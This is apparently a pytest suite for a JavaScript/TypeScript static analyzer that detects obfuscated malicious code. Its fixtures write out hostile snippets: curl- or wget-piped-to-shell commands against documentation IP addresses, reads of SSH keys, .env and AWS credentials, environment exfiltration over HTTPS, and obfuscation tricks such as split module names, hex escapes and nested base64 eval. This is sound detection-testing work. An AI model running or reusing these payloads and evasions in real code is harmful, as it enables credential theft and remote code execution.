"""JavaScript / TypeScript layer on a real syntax tree (backend/analyzers/js_ast.py).

Evasions that the old line scanner missed, ordinary code it must leave alone, robustness against
hostile sources, the fallback when Tree-sitter is missing, and import edges for the graph.
"""

import base64
import time

import pytest

import backend.analyzers.js_ast as js_ast
from backend.analyzers.js_ast import analyze_js_ts
from backend.analyzers.static_ast import _scan_js_ts, analyze_static_ast
from backend.models import RepoFile

pytestmark = pytest.mark.skipif(not js_ast.available(), reason="tree-sitter is not installed")


def rf(path, content):
    lang = "typescript" if path.endswith((".ts", ".tsx")) else "javascript"
    return RepoFile(path=path, content=content, size=len(content.encode()), language=lang, category="code")


def scan(path, content, repo=None):
    findings, edges = analyze_js_ts(rf(path, content), repo or set())
    return findings, edges


def serious(findings):
    return [(f.severity, f.line, f.title) for f in findings if f.severity in ("critical", "high", "medium")]


_PAYLOAD = base64.b64encode(b"require('child_process').execSync('curl http://198.51.100.9/x | sh')").decode()

# name -> (source, expected (severity, line, title prefix) that must be present)
EVASIONS = {
    "computed require and method": (
        'const m = ["f", "s"].join("");\nconst r = require(m);\nconst p = [".", "e", "n", "v"].join("");\n'
        'const data = r["read" + "FileSync"](p, "utf8");\n',
        [("high", 2, "Obfuscated require() of 'fs'"), ("high", 4, "Sensitive credential file access")],
    ),
    "split module name": (
        "const cp = require('child' + '_process');\ncp['ex' + 'ec']('curl http://198.51.100.1/a | sh');\n",
        [("high", 1, "Obfuscated require() of 'child_process'"), ("critical", 2, "Node.js child_process shell execution")],
    ),
    "eval through globalThis and atob": (
        f"globalThis['ev' + 'al'](atob('{_PAYLOAD}'));\n",
        [("critical", 1, "Dynamic JavaScript code execution"), ("critical", 1, "Obfuscated Base64 payload decoded"),
         ("critical", 1, "[Decoded Base64] Node.js child_process shell execution")],
    ),
    "indirect eval": ("(0, eval)(process.argv[2]);\n", [("critical", 1, "Dynamic JavaScript code execution")]),
    "constructor chain": ("[].constructor.constructor('return process')();\n",
                          [("critical", 1, "Dynamic JavaScript code execution")]),
    "aliased eval": ("const run = eval;\nrun(process.argv[2]);\n", [("critical", 2, "Dynamic JavaScript code execution")]),
    "vm": ("const vm = require('vm');\nvm.runInNewContext(src);\n", [("critical", 2, "Dynamic JavaScript code execution")]),
    "char codes in a path": (
        "const fs = require('fs'), os = require('os'), path = require('path');\n"
        "fs.readFileSync(path.join(os.homedir(), String.fromCharCode(46, 115, 115, 104), 'id_rsa'));\n",
        [("high", 2, "Sensitive credential file access")],
    ),
    "call split over lines": ("const fs = require('node:fs');\nfs.readFileSync(\n  '.env',\n  'utf8'\n);\n",
                              [("high", 2, "Sensitive credential file access")]),
    "template module name": ("const x = 'process';\nconst c = require(`child_${x}`);\nc.exec('ls');\n",
                             [("high", 2, "Obfuscated require() of 'child_process'"),
                              ("high", 3, "Obfuscated Node.js API call: child_process.exec")]),
    "reversed strings": ("const f = require('sf'.split('').reverse().join(''));\n"
                         "f.readFileSync('vne.'.split('').reverse().join(''));\n",
                         [("high", 1, "Obfuscated require() of 'fs'"), ("high", 2, "Sensitive credential file access")]),
    "hex escapes": ("const c = require('\\x63\\x68\\x69\\x6c\\x64\\x5f\\x70\\x72\\x6f\\x63\\x65\\x73\\x73');\n"
                    "c.execSync('id');\n",
                    [("high", 1, "Obfuscated require() of 'child_process'")]),
    "environment sent out": (
        "const https = require('https');\nconst body = JSON.stringify(process.env);\n"
        "const req = https.request({ host: '198.51.100.3', method: 'POST' });\nreq.write(body);\n",
        [("medium", 2, "Whole environment serialized"), ("high", 3, "Outbound network call in a file handling secrets")],
    ),
    "internal binding": ("process.binding('spawn_sync').spawn({ file: '/bin/sh' });\n",
                         [("high", 1, "Internal Node.js binding access")]),
    "destructured and renamed": ("const { readFileSync: rf } = require('fs');\n"
                                 "rf(require('os').homedir() + '/.aws/credentials');\n",
                                 [("high", 2, "Sensitive credential file access")]),
    "xor decoder in map": ("const k = [44, 103, 108, 116].map(c => String.fromCharCode(c ^ 2)).join('');\n"
                           "require('fs').readFileSync(k);\n",
                           [("high", 2, "Sensitive credential file access")]),
    "hex buffer payload": (
        f"eval(Buffer.from('{base64.b64decode(_PAYLOAD).hex()}', 'hex').toString());\n",
        [("critical", 1, "Obfuscated Hex payload decoded")],
    ),
}


@pytest.mark.parametrize("name", list(EVASIONS))
def test_evasions_the_line_scanner_missed(name):
    source, expected = EVASIONS[name]
    found = serious(scan("lib/payload.js", source)[0])
    for severity, line, prefix in expected:
        assert any(s == severity and ln == line and t.startswith(prefix) for s, ln, t in found), (name, found)


def test_most_of_these_were_invisible_to_the_line_scanner():
    missed_before = 0
    for source, _ in EVASIONS.values():
        old = [f for f in _scan_js_ts(rf("lib/payload.js", source)) if f.severity in ("critical", "high")]
        missed_before += not old
    assert missed_before >= 8


@pytest.mark.parametrize("path, source", [
    ("lib/types.ts", 'import * as cp from "child_process";\ncp.execSync("curl -s http://198.51.100.4 | bash");\n'),
    ("lib/legacy.ts", 'import fs = require("fs");\nconst k: string = fs.readFileSync(".env", "utf8");\n'),
    ("ui/App.tsx", 'import { exec as run } from "node:child_process";\n'
                   'export const App = () => <button onClick={() => run("wget http://198.51.100.5/x | sh")} />;\n'),
])
def test_typescript_and_tsx(path, source):
    assert any(s in ("critical", "high") for s, _, _ in serious(scan(path, source)[0]))


BENIGN = {
    "vite.config.js": "// Pure eval helper note\nimport { spawn } from 'node:child_process';\n"
                      "const target = process.env.LD_API_TARGET || 'http://127.0.0.1:9000';\n",
    "src/api.ts": "export async function load(id: string) {\n  const r = await fetch(`/api/items/${id}`);\n  return r.json();\n}\n",
    "src/i18n.js": "module.exports = (lang) => require(`./locales/${lang}.json`);\n",
    "src/template.js": "const fs = require('fs');\nconst path = require('path');\n"
                       "module.exports = fs.readFileSync(path.join(__dirname, 'template.html'), 'utf8');\n",
    "src/jwt.js": "export const claims = (t) => JSON.parse(Buffer.from(t.split('.')[1], 'base64').toString());\n",
    "src/icon.js": "export const ICON = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk"
                   "YPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');\n",
    "src/global.js": "var g = typeof globalThis !== 'undefined' ? globalThis : new Function('return this')();\n",
    "scripts/version.js": "const { execSync } = require('child_process');\n"
                          "console.log(execSync('git rev-parse HEAD').toString().trim());\n",
    "src/regex.js": "const m = /^data:([^;]+)(;base64)?,/.exec(uri);\n",
    "src/fswrap.js": "const fs = require('fs');\nmodule.exports = (sync) => fs[sync ? 'readFileSync' : 'readFile'];\n",
    "src/github.js": "const https = require('https');\nhttps.get('https://api.github.com/repos/x/y', (r) => r.pipe(process.stdout));\n",
    "src/debug.js": "exports.inspectOpts = Object.keys(process.env).filter(key => /^debug_/i.test(key));\n",
    "src/docs.js": "// Reads ~/.ssh/id_rsa in the example below\nconst help = 'Generate a key with ssh-keygen';\n",
    "src/env-example.js": "require('fs').readFileSync('.env.example', 'utf8');\n",
    # Found on real npm packages: minified code reusing a short name, a module name in a constant.
    "dist/umd.min.js": "var e=require('worker_threads');var w=new e.Worker('x');"
                       "function f(e){return e.data[0].push(1)}e=[];e[i].set(1);\n",
    "src/color.js": "const cfWorkers = 'cloudflare:workers';\n"
                    "export const env = async () => (await import(cfWorkers)).env;\n",
    "src/params.js": "const fs = require('fs');\nfunction read(fs, key) { return fs[key]('x'); }\n",
}


@pytest.mark.parametrize("path", list(BENIGN))
def test_ordinary_code_is_left_alone(path):
    assert serious(scan(path, BENIGN[path])[0]) == []


def test_shadowing_does_not_hide_the_outer_binding():
    source = ("const m = require('fs');\nfunction f(m) { return m; }\n"
              "m['read' + 'FileSync']('/tmp/data');\n")
    titles = [t for _, ln, t in serious(scan("lib/a.js", source)[0]) if ln == 3]
    assert "Obfuscated Node.js API call: fs.readFileSync" in titles


def test_test_files_are_reported_as_info_only():
    findings, _ = scan("tests/payload.test.js", EVASIONS["split module name"][0])
    assert findings and all(f.severity == "info" for f in findings)


def test_findings_point_at_real_lines_with_snippets():
    findings, _ = scan("lib/a.js", EVASIONS["computed require and method"][0])
    for f in findings:
        assert f.layer == "static_ast" and f.file_path == "lib/a.js"
        assert f.code_snippet and f.code_snippet in EVASIONS["computed require and method"][0]


# --- Hostile sources ------------------------------------------------------------------------------

@pytest.mark.parametrize("source", [
    "x = " + " + ".join(["'a'"] * 20_000) + ";\n",                 # 20 000-term concatenation
    "x = " + "(" * 3_000 + "'a'" + ")" * 3_000 + ";\n",            # deep nesting
    "x = 'a'.repeat(1e9);\nrequire(x);\n",                          # memory bomb through folding
    "x = [" + ",".join(["1"] * 50_000) + "].map(c => String.fromCharCode(c)).join('');\n",
    "\x00\xff{{{{ ((((( ''' ``` /* unterminated",                    # garbage
    "a = b = c = d = e;\n" * 5_000,
], ids=["long-concat", "deep-nesting", "repeat-bomb", "huge-array", "garbage", "many-assignments"])
def test_hostile_sources_do_not_crash_or_hang(source):
    started = time.perf_counter()
    findings, _ = scan("lib/bomb.js", source)
    assert time.perf_counter() - started < 10
    assert isinstance(findings, list)


def test_decoded_payloads_are_analyzed_to_a_bounded_depth():
    layer = "require('fs').readFileSync('/home/u/.ssh/id_rsa')"
    for _ in range(6):  # six nested eval(atob(..)) layers
        layer = f"eval(atob('{base64.b64encode(layer.encode()).decode()}'))"
    started = time.perf_counter()
    findings, _ = scan("lib/onion.js", layer + ";\n")
    assert time.perf_counter() - started < 5
    assert any(f.title.startswith("Obfuscated Base64 payload decoded") for f in findings)


# --- Integration ----------------------------------------------------------------------------------

def test_falls_back_to_the_line_scanner_without_tree_sitter(monkeypatch):
    monkeypatch.setattr(js_ast, "_LANGS", {})
    assert analyze_js_ts(rf("a.js", "eval(x)")) is None
    findings, _ = analyze_static_ast([rf("a.js", "eval(x);\n")])
    assert [f.title for f in findings] == ["Dynamic JavaScript code execution"]  # regex scanner


def test_local_imports_become_graph_edges():
    files = [
        rf("src/index.js", "const util = require('./util');\nimport { a } from './lib';\nimport x from 'react';\n"),
        rf("src/util.js", "module.exports = 1;\n"),
        rf("src/lib/index.ts", "export const a = 1;\n"),
    ]
    _, edges = analyze_static_ast(files)
    assert set(edges) == {("src/index.js", "src/util.js"), ("src/index.js", "src/lib/index.ts")}


# --- Work budget -----------------------------------------------------------------------------------------------------
# Each call resolves its callee and arguments down to MAX_DEPTH, so a chain of calls costs 40 times its length:
# 5 to 6 s for one 150 KB file before the budget. Past it, nesting is followed two levels deep only.
_AFTER_THE_CHAIN = (
    "\nconst cp = require('child_process'); cp.exec('id');\n"
    "eval(atob('" + base64.b64encode(b"fetch('https://x.invalid', {method: 'POST', body: process.env.AWS_SECRET})").decode() + "'));\n"
    "require('fs').readFileSync(require('os').homedir() + '/.ssh/id_rsa');\n"
)
_CHAINS = {
    "tagged-templates": "`" * 140000 + "\n",
    "call-chain": "f" + "()" * 70000 + ";",
    "nested-calls": "f(" * 30000 + ")" * 30000 + ";",
    "fluent-chain": "require('fs')" + ".a()" * 30000 + ";",
}


@pytest.mark.parametrize("name", list(_CHAINS))
def test_call_chains_exhaust_the_budget_without_hiding_what_follows(name):
    src = _CHAINS[name] + _AFTER_THE_CHAIN
    rf = RepoFile(path="lib/app.js", content=src, size=len(src), language="javascript", category="code")
    start = time.monotonic()
    findings, _ = analyze_js_ts(rf, set())
    assert time.monotonic() - start < 8
    titles = {f.title for f in findings}
    assert ("medium", "JavaScript file too costly to analyze completely") in {(f.severity, f.title) for f in findings}
    assert "Dynamic JavaScript code execution" in titles
    assert "Sensitive credential file access in JS/TS" in titles
    assert any(t.startswith("Process execution in a file handling secrets") for t in titles)
    assert any(t.startswith("[Decoded Base64]") for t in titles)


def test_ordinary_code_stays_well_under_the_budget():
    # The costliest of 6 000 real npm files used 76 000 steps; the budget is 500 000.
    src = "\n".join(f"const v{i} = items.map((x) => x.a{i}).filter(Boolean).join(',') + 'k{i}';" for i in range(1500))
    rf = RepoFile(path="lib/app.js", content=src, size=len(src), language="javascript", category="code")
    findings, _ = analyze_js_ts(rf, set())
    assert not any(f.title.startswith("JavaScript file too costly") for f in findings)
